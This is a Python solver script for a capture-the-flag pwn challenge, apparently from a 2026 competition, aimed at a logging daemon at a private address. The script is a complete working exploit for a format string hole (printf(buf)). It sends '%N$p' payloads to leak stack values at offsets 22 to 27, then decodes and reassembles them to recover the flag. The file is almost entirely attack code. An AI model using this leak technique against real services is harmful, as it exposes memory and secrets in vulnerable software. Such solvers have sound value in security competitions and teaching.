#!/usr/bin/env python3
"""
Solver for Pwn Challenge 1 (ID: 93) - CTF Da Nang 2026
Vulnerability: Format String Vulnerability in Logging Daemon (printf(buf))
Target: 172.31.102.101:10157
"""
import socket
import sys

HOST = "172.31.102.101"
PORT = 10157

def get_stack_dword(offset: int, host: str = HOST, port: int = PORT) -> bytes:
    s = socket.socket()
    s.settimeout(10)
    s.connect((host, port))
    s.recv(1024)
    s.sendall(f"%{offset}$p\n".encode())
    resp = b""
    while True:
        try:
            chunk = s.recv(1024)
            if not chunk:
                break
            resp += chunk
        except Exception:
            break
    s.close()

    text = resp.decode('latin1', errors='ignore')
    if "LOG: " in text:
        val = text.split("LOG: ")[1].split("\n")[0].strip()
        if val.startswith("0x"):
            raw_hex = val[2:]
            if len(raw_hex) % 2 == 1:
                raw_hex = "0" + raw_hex
            return bytes.fromhex(raw_hex)[::-1]
    return b""

def solve(host: str = HOST, port: int = PORT) -> str:
    flag_bytes = b""
    for offset in range(22, 28):
        chunk = get_stack_dword(offset, host, port)
        flag_bytes += chunk

    flag_str = flag_bytes.decode('ascii', errors='ignore').strip("\x00")
    if "}" in flag_str:
        flag_str = flag_str[:flag_str.index("}") + 1]
    return flag_str

if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else PORT
    print(f"[*] Connecting to {host}:{port}...")
    flag = solve(host, port)
    print(f"[+] Recovered flag: {flag}")
